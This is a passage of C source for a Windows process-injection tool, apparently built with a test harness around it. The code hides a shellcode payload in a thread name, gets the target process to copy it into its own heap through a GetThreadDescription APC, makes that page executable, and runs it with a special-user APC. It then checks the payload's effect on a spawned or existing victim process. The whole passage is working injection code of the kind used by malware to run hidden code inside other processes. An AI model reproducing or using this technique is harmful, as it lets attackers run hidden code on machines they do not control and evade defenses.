            fprintf(stderr, "[-] VirtualAllocEx scratch slot failed (error %lu)\n",
                    GetLastError());
            goto cleanup;
        }
        printf("[+] scratch slot: 0x%p (disposable VirtualAllocEx allocation)\n",
               scratch_addr);
    } else {
        ULONG_PTR initial = 0;
        scratch_addr = (LPVOID)(ULONG_PTR)(remote_peb + scratch_offset);
        if (ReadProcessMemory(h_proc, scratch_addr, &initial, sizeof(initial), NULL)) {
            printf("[+] scratch slot: PEB+0x%llx = 0x%p (initial 0x%llx)\n",
                   (unsigned long long)scratch_offset, scratch_addr,
                   (unsigned long long)initial);
        } else {
            printf("[+] scratch slot: PEB+0x%llx = 0x%p (unreadable initial value)\n",
                   (unsigned long long)scratch_offset, scratch_addr);
        }
    }

    /* 4. Stage the payload as a kernel thread name. NtSetInformationThread
     * takes a UNICODE_STRING with an even byte length; pad odd payloads with a
     * zero byte and copy raw bytes so embedded NUL bytes are preserved. */
    {
        DWORD name_len = (sc_size + 1u) & ~1u;
        BYTE *name_buf = (BYTE *)calloc(name_len, 1);
        UNICODE_STRING us;
        NTSTATUS st;

        if (!name_buf) {
            fprintf(stderr, "[-] out of memory preparing thread name\n");
            goto cleanup;
        }
        memcpy(name_buf, sc, sc_size);
        us.Length = (USHORT)name_len;
        us.MaximumLength = (USHORT)name_len;
        us.Buffer = (PWSTR)name_buf;

        st = g_pNtSetInformationThread(h_thread, THREAD_NAME_INFO_CLASS,
                                       &us, sizeof(us));
        free(name_buf);
        if (!NT_SUCCESS(st)) {
            fprintf(stderr, "[-] NtSetInformationThread(ThreadNameInformation) "
                    "failed (status 0x%08lx)\n", (unsigned long)st);
            goto cleanup;
        }
        name_set = 1;
        printf("[+] NtSetInformationThread(ThreadNameInformation): staged %lu bytes "
               "(padded to %lu, raw NUL-safe)\n",
               (unsigned long)sc_size, (unsigned long)name_len);
    }

    /* 5. Queue GetThreadDescription(NtCurrentThread(), scratch) as a
     * special-user APC on the same thread. */
    {
        const char *api_used = NULL;
        NTSTATUS st = 0;
        DWORD err = 0;
        PVOID pseudo_current_thread = (PVOID)(ULONG_PTR)(LONG_PTR)-2;
        if (!queue_special_apc(h_thread, (PVOID)(void *)g_pGetThreadDescription,
                               pseudo_current_thread, scratch_addr, NULL,
                               0, &api_used, &st, &err)) {
            if (err != 0) {
                fprintf(stderr, "[-] GetThreadDescription APC queue failed (error %lu)\n",
                        (unsigned long)err);
            } else {
                fprintf(stderr, "[-] GetThreadDescription APC queue failed "
                        "(status 0x%08lx)\n", (unsigned long)st);
            }
            goto cleanup;
        }
        printf("[+] queued GetThreadDescription APC: tid=%lu routine=0x%p api=%s\n",
               (unsigned long)target_tid, (void *)g_pGetThreadDescription, api_used);
    }

    /* 6. Wait for the remote heap pointer and validate the copied payload. */
    if (!wait_for_payload_pointer(h_proc, scratch_addr, sc, sc_size,
                                  timeout_ms, &remote_buf)) {
        fprintf(stderr,
                "[-] GetThreadDescription did not return the payload pointer within "
                "%lu ms (target thread may not be returning to user mode, or the "
                "scratch slot is not usable; try --thread-id or --scratch-alloc)\n",
                (unsigned long)timeout_ms);
        goto cleanup;
    }
    printf("[+] remote payload buffer: 0x%p (%lu bytes verified via GetThreadDescription)\n",
           remote_buf, (unsigned long)sc_size);

    /* 7. The returned buffer is a heap allocation, so make the containing page
     * RWX (it cannot safely be made RX while the heap uses the same page). */
    if (!VirtualProtectEx(h_proc, remote_buf, sc_size,
                          PAGE_EXECUTE_READWRITE, &old_protect)) {
        fprintf(stderr, "[-] VirtualProtectEx(RWX) failed (error %lu)\n", GetLastError());
        goto cleanup;
    }
    protection_changed = 1;
    printf("[+] VirtualProtectEx: heap page -> PAGE_EXECUTE_READWRITE "
           "(old protect=0x%lx)\n", (unsigned long)old_protect);

    /* 8. Execute the payload with a special-user APC. */
    {
        const char *api_used = NULL;
        NTSTATUS st = 0;
        DWORD err = 0;
        if (!queue_special_apc(h_thread, remote_buf, NULL, NULL, NULL,
                               1, &api_used, &st, &err)) {
            if (err != 0) {
                fprintf(stderr, "[-] execution APC queue failed (error %lu)\n",
                        (unsigned long)err);
            } else {
                fprintf(stderr, "[-] execution APC queue failed (status 0x%08lx)\n",
                        (unsigned long)st);
            }
            goto cleanup;
        }
        exec_queued = 1;
        printf("[+] queued execution APC: tid=%lu routine=0x%p api=%s\n",
               (unsigned long)target_tid, remote_buf, api_used);
    }

    /* 9. Wait for / verify the payload side effect. */
    if (result_check && strcmp(result_check, "create_temp_file") == 0) {
        WCHAR path[MAX_PATH + 64];
        if (!wait_for_temp_file(target_pid, timeout_ms)) {
            fprintf(stderr,
                    "[-] expected temp file not found for pid %lu within %lu ms "
                    "(target thread may not have returned to user mode)\n",
                    (unsigned long)target_pid, (unsigned long)timeout_ms);
            goto cleanup;
        }
        if (WaitForSingleObject(h_proc, 0) == WAIT_OBJECT_0) {
            process_exited = 1;
            GetExitCodeProcess(h_proc, &process_code);
            fprintf(stderr, "[-] target exited unexpectedly during create_temp_file "
                            "(exit code=%lu)\n", (unsigned long)process_code);
            goto cleanup;
        }
        if (build_temp_file_path(path, sizeof(path) / sizeof(path[0]), target_pid)) {
            wprintf(L"[+] verified temp file created: %ls\n", path);
        } else {
            printf("[+] verified temp file created for pid %lu\n",
                   (unsigned long)target_pid);
        }
        Sleep(SETTLE_MS); /* let the shellcode return to the APC dispatcher */
    } else if (result_check && strcmp(result_check, "exit_error") == 0) {
        wait_res = WaitForSingleObject(h_proc, timeout_ms);
        if (wait_res == WAIT_TIMEOUT) {
            fprintf(stderr,
                    "[-] target did not execute the payload within %lu ms "
                    "(target thread may not have returned to user mode)\n",
                    (unsigned long)timeout_ms);
            goto cleanup;
        }
        if (wait_res != WAIT_OBJECT_0) {
            fprintf(stderr, "[-] WaitForSingleObject failed (result %lu, error %lu)\n",
                    (unsigned long)wait_res, GetLastError());
            goto cleanup;
        }
        process_exited = 1;
        GetExitCodeProcess(h_proc, &process_code);
        printf("[+] target process exited, exit code=%lu\n", (unsigned long)process_code);
        if (process_code != 42) {
            fprintf(stderr, "[-] expected target exit code 42, got %lu\n",
                    (unsigned long)process_code);
            goto cleanup;
        }
        printf("[+] verified target terminated by shellcode with exit code 42\n");
    } else {
        DWORD settle = timeout_ms;
        if (spawned && settle > 500) {
            settle = 500;
        }
        printf("[*] waiting %lu ms for special-user APC delivery\n",
               (unsigned long)settle);
        if (WaitForSingleObject(h_proc, settle) == WAIT_OBJECT_0) {
            process_exited = 1;
            GetExitCodeProcess(h_proc, &process_code);
            printf("[+] target process exited during wait, exit code=%lu\n",
                   (unsigned long)process_code);
        } else {
            printf("[+] target process still running\n");
        }
        if (result_check && strcmp(result_check, "print_message") == 0) {
            char outbuf[4096];
            size_t outlen = 0;
            if (process_exited) {
                fprintf(stderr, "[-] target exited unexpectedly during print_message "
                                "(exit code=%lu)\n", (unsigned long)process_code);
                goto cleanup;
            }
            if (!spawned) {
                fprintf(stderr, "[-] print_message output is not observable on an existing "
                                "--pid target; use create_temp_file to verify\n");
                goto cleanup;
            }
            if (wait_for_output(h_victim_out, "MutaGen-ICE", timeout_ms,
                                outbuf, sizeof(outbuf), &outlen)) {
                fwrite(outbuf, 1, outlen, stdout);
                fflush(stdout);
                printf("[+] verified print_message output: MutaGen-ICE\n");
            } else {
                fwrite(outbuf, 1, outlen, stdout);
                fflush(stdout);
                fprintf(stderr, "[-] print_message output 'MutaGen-ICE' not observed on victim "
                                "stdout within %lu ms\n", (unsigned long)timeout_ms);
                goto cleanup;
            }
        } else if (!result_check && !spawned) {
            printf("[*] raw shellcode delivery is not remotely verifiable on an existing "
                   "--pid target\n");
        }
    }

    rc = 0;

cleanup:
    /* Restore the heap page protection on success, or if the execution APC was
     * never queued. If an execution APC may still be pending, leave RWX so a
     * delayed APC does not fault on NX memory. */
    if (protection_changed && h_proc && remote_buf && !process_exited) {
        if (rc == 0 || !exec_queued) {
            DWORD tmp = 0;
            if (VirtualProtectEx(h_proc, remote_buf, sc_size, old_protect, &tmp)) {
                printf("[+] VirtualProtectEx: restored heap page protection 0x%lx\n",
                       (unsigned long)old_protect);
                protection_changed = 0;
            } else {
                fprintf(stderr, "[-] VirtualProtectEx(restore 0x%lx) failed (error %lu)\n",
                        (unsigned long)old_protect, GetLastError());
            }
        } else {
            printf("[*] execution APC may still be pending; leaving heap page RWX at 0x%p\n",
                   remote_buf);
        }
    }

    if (name_set && h_thread && !process_exited) {
        clear_thread_name(h_thread);
        name_set = 0;
    }

    /* Queue RtlFreeHeap for the remote GetThreadDescription allocation only
     * after the payload has completed and its page protection was restored. */
    if (rc == 0 && !process_exited && remote_buf && h_proc && h_thread &&
        g_pNtQueueApcThreadEx2 && g_pRtlFreeHeap && remote_peb) {
        ULONG_PTR process_heap = 0;
        if (ReadProcessMemory(h_proc, (LPCVOID)(ULONG_PTR)(remote_peb + PEB_PROCESS_HEAP_OFFSET),
                              &process_heap, sizeof(process_heap), NULL) &&
            process_heap != 0) {
            const char *api_used = NULL;
            NTSTATUS st = 0;
            DWORD err = 0;
            if (queue_special_apc(h_thread, g_pRtlFreeHeap,
                                  (PVOID)process_heap, NULL, remote_buf,
                                  0, &api_used, &st, &err)) {
                printf("[+] queued remote RtlFreeHeap: heap=0x%p buffer=0x%p\n",
                       (void *)process_heap, remote_buf);
            } else {
                printf("[*] could not queue remote RtlFreeHeap (heap buffer 0x%p left "
                       "allocated)\n", remote_buf);
            }
        }
    }

    if (scratch_alloc && h_proc && scratch_addr && !process_exited) {
        if (VirtualFreeEx(h_proc, scratch_addr, 0, MEM_RELEASE)) {
            printf("[+] VirtualFreeEx: scratch slot 0x%p\n", scratch_addr);
        } else {
            fprintf(stderr, "[-] VirtualFreeEx(scratch) failed (error %lu)\n", GetLastError());
        }
    }

    if (h_thread) CloseHandle(h_thread);
    if (h_proc)   CloseHandle(h_proc);
    if (h_victim_out) CloseHandle(h_victim_out);

    if (spawned && !keep_victim) {
        if (!process_exited && pi.hProcess) {
            printf("[*] cleanup: terminating spawned victim pid=%lu\n",
                   (unsigned long)target_pid);
            TerminateProcess(pi.hProcess, 0);
        }
        if (pi.hThread)  CloseHandle(pi.hThread);
        if (pi.hProcess) CloseHandle(pi.hProcess);
    } else if (spawned && pi.hThread) {
        CloseHandle(pi.hThread);
        if (pi.hProcess) CloseHandle(pi.hProcess);
    }

    if (!spawned) {
        printf("[*] cleanup: handles closed; existing target left running\n");
    }

    if (sc_owned) {
        free((void *)sc);
    }

    return rc;
}
